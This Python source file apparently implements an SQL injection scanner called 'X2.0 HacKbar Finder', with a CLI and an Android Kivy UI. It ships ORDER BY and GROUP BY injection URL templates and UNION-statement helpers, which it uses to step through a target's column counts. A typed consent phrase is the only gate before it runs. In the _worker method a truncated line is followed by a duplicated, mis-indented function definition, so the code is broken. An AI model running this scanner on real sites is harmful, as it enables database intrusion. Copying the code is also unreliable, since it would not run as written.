#!/usr/bin/env python3
"""
X2.0 HacKbar Finder — Sigma Team X2.0 Mission
Dev: Md Somrat Hossian
Consent-gated SQLi column-count scanner. CLI on desktop, Kivy UI on Android.
"""

import argparse
import logging
import os
import sys
import threading
import time
from dataclasses import dataclass, field
from datetime import datetime
from typing import List, Optional

from scanner.modes import run_simple_pattern, run_cumulative_pattern

REQUIRED_CONSENT = "I-OWN-THIS-TARGET"
APP_TITLE = "X2.0 HacKbar Finder"
DEVELOPER = "Md Somrat Hossian"
TEAM = "Sigma Team — X2.0 Mission"
TEAM_TAGLINE = "Cyber Security & Ethical Hacking Group · ★ Save Bangladesh ★"

DEFAULT_STEPS = [
    ("simple",     "https://example.com/index.php?id=1+ORDER+BY+{}--+-"),
    ("simple",     "https://example.com/index.php?id=1+GROUP+BY+{}--+-"),
    ("cumulative", "https://example.com/index.php?id=1+ORDER+BY+"),
    ("cumulative", "https://example.com/index.php?id=1+GROUP+BY+"),
]


@dataclass
class Hit:
    mode: str
    step: int
    url: str
    status: int
    timestamp: str


@dataclass
class ResultStore:
    hits: List[Hit] = field(default_factory=list)
    total_requests: int = 0
    current_step: int = 0
    max_step: int = 100
    started_at: Optional[float] = None
    finished_at: Optional[float] = None
    stop_requested: bool = False

    def start(self, max_step: int) -> None:
        self.started_at = time.monotonic()
        self.max_step = max_step
        self.finished_at = None
        self.stop_requested = False

    def elapsed(self) -> float:
        if self.started_at is None:
            return 0.0
        end = self.finished_at if self.finished_at else time.monotonic()
        return end - self.started_at

    def add_hit(self, mode: str, step: int, url: str, status: int) -> Hit:
        h = Hit(mode=mode, step=step, url=url, status=status,
                timestamp=datetime.now().strftime("%H:%M:%S"))
        self.hits.append(h)
        return h

    def summary(self) -> str:
        lines = [
            "=" * 56,
            f"{APP_TITLE} — SCAN SUMMARY",
            "=" * 56,
            f"Requests sent : {self.total_requests}",
            f"Elapsed       : {self.elapsed():.1f}s",
            f"Hits          : {len(self.hits)}",
            f"Developer     : {DEVELOPER}",
        ]
        if self.hits:
            lines.append("")
            lines.append("Findings:")
            for h in self.hits:
                lines.append(f"  [{h.timestamp}] {h.mode} step={h.step} status={h.status}")
                lines.append(f"    {h.url}")
        if self.stop_requested:
            lines.append("")
            lines.append("(stopped by user)")
        lines.append("=" * 56)
        return "\n".join(lines)


def setup_logging(verbose: bool) -> logging.Logger:
    logging.basicConfig(
        level=logging.DEBUG if verbose else logging.INFO,
        format="%(asctime)s [%(levelname)s] %(message)s",
    )
    return logging.getLogger("hackbarfinder")


def run_cli(args, logger) -> int:
    if args.consent != REQUIRED_CONSENT:
        logger.error("Refusing to run: pass --consent %s", REQUIRED_CONSENT)
        return 2

    progress_dir = args.progress_dir or os.path.expanduser("~/.hackbarfinder_progress")
    os.makedirs(progress_dir, exist_ok=True)
    store = ResultStore()
    store.start(args.max_n)

    def log(msg: str) -> None:
        print(msg)
        logger.debug(msg)

    def on_hit(mode, step, url, status):
        store.add_hit(mode, step, url, status)
        log(f"✅ HIT at {mode} step {step} (status {status})")

    def on_progress(step, total):
        store.current_step = step
        store.total_requests += 1

    if args.url:
        if args.mode == "simple":
            run_simple_pattern(args.url, progress_dir, args.max_n, args.delay,
                               log, store, on_hit, on_progress)
        else:
            run_cumulative_pattern(args.url, progress_dir, args.max_n,
                                   args.delay, log, store, on_hit, on_progress)
    else:
        for mode, url in DEFAULT_STEPS:
            if store.stop_requested:
                break
            if mode == "simple":
                run_simple_pattern(url, progress_dir, args.max_n, args.delay,
                                   log, store, on_hit, on_progress)
            else:
                run_cumulative_pattern(url, progress_dir, args.max_n,
                                       args.delay, log, store, on_hit, on_progress)

    store.finished_at = time.monotonic()
    print("\n" + store.summary())
    return 0


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(
        description=f"{APP_TITLE} — Dev: {DEVELOPER}",
        formatter_class=argparse.ArgumentDefaultsHelpFormatter,
    )
    p.add_argument("--url", help="Base URL pattern (with {} for simple mode)")
    p.add_argument("--mode", choices=["simple", "cumulative"], default="simple")
    p.add_argument("--max-n", type=int, default=100)
    p.add_argument("--delay", type=float, default=1.0)
    p.add_argument("--progress-dir")
    p.add_argument("--consent", required=True)
    p.add_argument("--verbose", "-v", action="store_true")
    return p


def run_kivy() -> int:
    from kivy.app import App
    from kivy.clock import Clock
    from kivy.metrics import dp
    from kivy.uix.boxlayout import BoxLayout
    from kivy.uix.label import Label
    from kivy.uix.textinput import TextInput
    from kivy.uix.button import Button
    from kivy.uix.spinner import Spinner
    from kivy.uix.scrollview import ScrollView
    from kivy.uix.progressbar import ProgressBar
    from kivy.uix.popup import Popup
    from kivy.uix.gridlayout import GridLayout
    from kivy.uix.image import Image
    from kivy.core.window import Window

    from scanner.browser import BrowserPane
    from scanner.autobrowse import autobrowse_simple, autobrowse_cumulative
    from scanner.filters import FilterConfig, format_line
    from scanner.union_paths import UNION_METHODS, get_method, build_full_template

    Window.clearcolor = (0.04, 0.055, 0.08, 1)

    def asset_path(name: str) -> str:
        base = os.path.dirname(os.path.abspath(__file__))
        return os.path.join(base, "assets", name)

    class Root(BoxLayout):
        def __init__(self, **kw):
            super().__init__(orientation="vertical", padding=dp(8),
                             spacing=dp(6), **kw)
            self.store = ResultStore()
            self.filter = FilterConfig(show_200=False, show_hits_only=False)
            self.pane = BrowserPane(parent_widget=self)
            self.scan_thread = None
            self._log_lines = []
            self._union_popup = None
            self.active_tab = "log"

            header = BoxLayout(size_hint_y=None, height=dp(64), spacing=dp(8))
            icon_path = asset_path("icon.png")
            if os.path.exists(icon_path):
                header.add_widget(Image(source=icon_path,
                                        size_hint=(None, 1), width=dp(56)))
            title_box = BoxLayout(orientation="vertical")
            title_box.add_widget(Label(
                text="X2.0 HacKbar Finder", font_size=dp(15),
                color=(0.22, 0.83, 0.33, 1), halign="left", valign="middle"))
            title_box.add_widget(Label(
                text="SIGMA TEAM X2.0 · ★ Save Bangladesh ★",
                font_size=dp(10), color=(0.55, 0.58, 0.62, 1),
                halign="left", valign="middle"))
            header.add_widget(title_box)
            self.add_widget(header)

            self.url_input = TextInput(
                hint_text="Base URL with {} for simple mode",
                multiline=False, size_hint_y=None, height=dp(40))
            self.add_widget(self.url_input)

            row2 = BoxLayout(size_hint_y=None, height=dp(40), spacing=dp(6))
            self.mode_spinner = Spinner(
                text="simple", values=("simple", "cumulative"), size_hint_x=0.4)
            self.consent_input = TextInput(
                hint_text="Consent: I-OWN-THIS-TARGET", multiline=False)
            row2.add_widget(self.mode_spinner)
            row2.add_widget(self.consent_input)
            self.add_widget(row2)

            btn_row = BoxLayout(size_hint_y=None, height=dp(44), spacing=dp(6))
            self.run_btn = Button(text="Run Scan",
                                  background_color=(0.22, 0.83, 0.33, 1))
            self.run_btn.bind(on_press=self.on_run)
            self.stop_btn = Button(text="Stop",
                                   background_color=(0.85, 0.2, 0.2, 1),
                                   disabled=True)
            self.stop_btn.bind(on_press=self.on_stop)
            btn_row.add_widget(self.run_btn)
            btn_row.add_widget(self.stop_btn)
            self.add_widget(btn_row)

            action_row = BoxLayout(size_hint_y=None, height=dp(40), spacing=dp(6))
            self.union_btn = Button(text="Union",
                                    background_color=(0.85, 0.45, 0.2, 1))
            self.union_btn.bind(on_press=self.open_union_popup)
            self.filter_btn = Button(text="Filter",
                                     background_color=(0.2, 0.2, 0.25, 1))
            self.filter_btn.bind(on_press=self.toggle_filter)
            self.about_btn = Button(text="About",
                                    background_color=(0.15, 0.35, 0.5, 1))
            self.about_btn.bind(on_press=self.open_about_popup)
            action_row.add_widget(self.union_btn)
            action_row.add_widget(self.filter_btn)
            action_row.add_widget(self.about_btn)
            self.add_widget(action_row)

            self.progress = ProgressBar(max=100, value=0,
                                        size_hint_y=None, height=dp(14))
            self.add_widget(self.progress)
            self.summary_label = Label(text="Idle. Ready.", font_size=dp(11),
                                       color=(0.55, 0.58, 0.62, 1),
                                       size_hint_y=None, height=dp(20))
            self.add_widget(self.summary_label)

            tab_row = BoxLayout(size_hint_y=None, height=dp(36), spacing=dp(4))
            self.tab_log = Button(text="Live Log",
                                  background_color=(0.1, 0.3, 0.2, 1))
            self.tab_find = Button(text="Findings",
                                   background_color=(0.15, 0.15, 0.18, 1))
            self.tab_preview = Button(text="Preview",
                                      background_color=(0.15, 0.15, 0.18, 1))
            self.tab_log.bind(on_press=lambda *_: self.show_tab("log"))
            self.tab_find.bind(on_press=lambda *_: self.show_tab("find"))
            self.tab_preview.bind(on_press=lambda *_: self.show_tab("preview"))
            tab_row.add_widget(self.tab_log)
            tab_row.add_widget(self.tab_find)
            tab_row.add_widget(self.tab_preview)
            self.add_widget(tab_row)

            self.scroll = ScrollView(size_hint=(1, 1))
            self.content = Label(text="", halign="left", valign="top",
                                 size_hint_y=None, color=(0.79, 0.82, 0.85, 1),
                                 font_size=dp(11), text_size=(None, None))
            self.content.bind(texture_size=self._resize)
            self.scroll.add_widget(self.content)
            self.add_widget(self.scroll)

            self.add_widget(Label(
                text=f"Dev : {DEVELOPER}  ·  Sigma Team X2.0",
                font_size=dp(10), color=(0.55, 0.58, 0.62, 1),
                size_hint_y=None, height=dp(20)))

        def _resize(self, *_):
            self.content.height = max(self.content.texture_size[1], dp(100))
            self.content.width = max(self.scroll.width - dp(10), dp(100))
            self.content.text_size = (self.content.width, None)

        def log(self, msg: str) -> None:
            Clock.schedule_once(lambda dt: self._append_log(msg), 0)

        def _append_log(self, msg: str) -> None:
            self._log_lines.append(msg)
            if self.active_tab == "log":
                self._render_log()

        def _render_log(self) -> None:
            self.content.text = "\n".join(self._log_lines[-400:])
            self._resize()

        def _render_findings(self) -> None:
            if not self.store.hits:
                self.content.text = "No findings yet."
            else:
                lines = []
                for h in self.store.hits:
                    lines.append(f"[{h.timestamp}] {h.mode.upper()} step={h.step} status={h.status}")
                    lines.append(f"  {h.url}")
                    lines.append("")
                self.content.text = "\n".join(lines)
            self._resize()

        def _render_preview(self) -> None:
            if not self.pane.last_url:
                self.content.text = "No page loaded yet."
            else:
                self.content.text = (
                    f"URL: {self.pane.last_url}\n"
                    f"Status: {self.pane.last_status}\n\n"
                    f"{self.pane.last_body[:15000]}"
                )
            self._resize()

        def show_tab(self, which: str) -> None:
            self.active_tab = which
            colors = {
                "log": (0.1, 0.3, 0.2, 1),
                "find": (0.15, 0.15, 0.18, 1),
                "preview": (0.15, 0.15, 0.18, 1),
            }
            self.tab_log.background_color = colors["log"] if which == "log" else (0.15, 0.15, 0.18, 1)
            self.tab_find.background_color = (0.1, 0.3, 0.2, 1) if which == "find" else (0.15, 0.15, 0.18, 1)
            self.tab_preview.background_color = (0.1, 0.3, 0.2, 1) if which == "preview" else (0.15, 0.15, 0.18, 1)
            if which == "log":
                self._render_log()
            elif which == "find":
                self._render_findings()
            else:
                self._render_preview()

        def toggle_filter(self, *_):
            if self.filter.show_all:
                self.filter = FilterConfig(show_200=False, show_hits_only=False)
                self.filter_btn.text = "Filter"
            elif self.filter.show_hits_only:
                self.filter = FilterConfig(show_200=True, show_all=True)
                self.filter_btn.text = "All"
            else:
                self.filter = FilterConfig(show_200=False, show_hits_only=True)
                self.filter_btn.text = "Hits"
            self.log(f"Filter -> {self.filter_btn.text}")

        def open_union_popup(self, *_):
            content = GridLayout(cols=1, spacing=dp(6), padding=dp(10),
                                 size_hint_y=None)
            content.bind(minimum_height=content.setter("height"))
            for m in UNION_METHODS:
                btn = Button(text=m["label"], size_hint_y=None, height=dp(46),
                             background_color=(0.15, 0.15, 0.18, 1))
                btn.bind(on_press=lambda b, mid=m["id"]: self.select_union(mid))
                content.add_widget(btn)
            scroll = ScrollView()
            scroll.add_widget(content)
            self._union_popup = Popup(
                title="Union Statements", content=scroll,
                size_hint=(0.95, 0.9),
                background_color=(0.07, 0.08, 0.1, 1))
            self._union_popup.open()

        def open_about_popup(self, *_):
            layout = BoxLayout(orientation="vertical", padding=dp(10),
                               spacing=dp(8))

            banner_path = asset_path("banner.png")
            if os.path.exists(banner_path):
                layout.add_widget(Image(source=banner_path, size_hint_y=0.4,
                                        allow_stretch=True, keep_ratio=True))

            info = (
                f"[b]X2.0 HacKbar Finder[/b]\n"
                f"{TEAM_TAGLINE}\n\n"
                f"[b]Purpose:[/b] Consent-gated column-count and Union-statement "
                f"scanner for authorized SQL injection auditing.\n"
                f"[b]Use only on systems you own or have written permission to test.[/b]\n\n"
                f"[b]Developer:[/b] {DEVELOPER}\n"
                f"[b]Version:[/b] 1.0.0\n"
                f"[b]Team:[/b] {TEAM}\n"
            )
            lbl = Label(text=info, markup=True, halign="left", valign="top",
                        color=(0.79, 0.82, 0.85, 1), font_size=dp(11),
                        size_hint_y=None)
            lbl.bind(texture_size=lambda inst, val: setattr(inst, "height", val[1]))
            scroll = ScrollView()
            scroll.add_widget(lbl)
            layout.add_widget(scroll)

            close_btn = Button(text="Close", size_hint_y=None, height=dp(44),
                               background_color=(0.22, 0.83, 0.33, 1))
            layout.add_widget(close_btn)

            popup = Popup(title="Sigma Team — About", content=layout,
                          size_hint=(0.92, 0.88),
                          background_color=(0.07, 0.08, 0.1, 1))
            close_btn.bind(on_press=popup.dismiss)
            popup.open()

        def select_union(self, method_id: str):
            m = get_method(method_id)
            if not m:
                self.log(f"❌ Unknown method: {method_id}")
                return
            base = self.url_input.text.strip()
            if not base:
                self.log(f"❌ Enter base URL first, then pick '{m['label']}'")
                return
            full = build_full_template(base, method_id)
            self.url_input.text = full
            self.mode_spinner.text = m["mode"]
            self.log(f"✔ Loaded '{m['label']}' -> {full}")
            if self._union_popup:
                self._union_popup.dismiss()

        def _update_summary(self, dt=None) -> None:
            s = self.store
            self.progress.value = s.current_step
            self.summary_label.text = (
                f"Step {s.current_step}/{s.max_step} | "
                f"Req {s.total_requests} | "
                f"Hits {len(s.hits)} | "
                f"{s.elapsed():.1f}s"
            )
            if self.active_tab == "find":
                self._render_findings()
            elif self.active_tab == "preview":
                self._render_preview()
            if self.store.started_at and not self.store.finished_at:
                Clock.schedule_once(self._update_summary, 0.5)

        def on_run(self, *_) -> None:
            if self.consent_input.text.strip() != REQUIRED_CONSENT:
                self.log("❌ Consent required. Type I-OWN-THIS-TARGET.")
                return
            url = self.url_input.text.strip()
            if not url:
                self.log("❌ URL is required.")
                return
            if self.scan_thread and self.scan_thread.is_alive():
                self.log("⚠️ Scan already running.")
                return
            if "{}" not in url and self.mode_spinner.text == "simple":
                self.log("⚠️ Simple mode needs {} in URL.")
                return

            self._log_lines = []
            self.content.text = ""
            self.store = ResultStore()
            self.store.start(100)

            self.run_btn.disabled = True
            self.stop_btn.disabled = False

            mode = self.mode_spinner.text
            self.log(f"▶ Starting {mode} scan: {url}")
            self.scan_thread = threading.Thread(
                target=self._worker, args=(mode, url), daemon=True)
            self.scan_thread.start()
            Clock.schedule_once(self._update_summary, 0)

        def on_stop(self, *_) -> None:
            self.store.stop_requested = True
            self.log("■ Stop requested...")

        def _worker(self, mode: str, url: str) -> None:
            progress_dir = os.path.expanduser("~/.hackbarfinder_progress")
            os.makedirs(progress_dir, exist_ok=True)

            def on_result(r):
                line = format_line(r.step

                                               def on_result(r):
                line = format_line(r.step, r.url, r.status, r.has_number, self.filter)
                if line:
                    self.log(line)
                if r.has_number:
                    self.store.add_hit(mode, r.step, r.url, r.status)
                self.store.current_step = r.step
                self.store.total_requests += 1
                Clock.schedule_once(lambda dt: self._update_summary(), 0)

            try:
                if mode == "simple":
                    autobrowse_simple(url, self.pane, progress_dir,
                                      store=self.store, on_result=on_result,
                                      logger=lambda m: None)
                else:
                    autobrowse_cumulative(url, self.pane, progress_dir,
                                          store=self.store, on_result=on_result,
                                          logger=lambda m: None)
            except Exception as exc:
                self.log(f"❌ Worker error: {exc}")
            finally:
                self.store.finished_at = time.monotonic()
                Clock.schedule_once(self._finish, 0)

        def _finish(self, dt=None) -> None:
            self.run_btn.disabled = False
            self.stop_btn.disabled = True
            self.log("")
            self.log(self.store.summary())
            self._update_summary()
            if self.store.hits:
                self.show_tab("find")

    class HackbarFinderApp(App):
        def build(self):
            self.title = APP_TITLE
            return Root()

    HackbarFinderApp().run()
    return 0


def main() -> int:
    if len(sys.argv) > 1:
        args = build_parser().parse_args()
        logger = setup_logging(args.verbose)
        return run_cli(args, logger)
    return run_kivy()


if __name__ == "__main__":
    sys.exit(main())
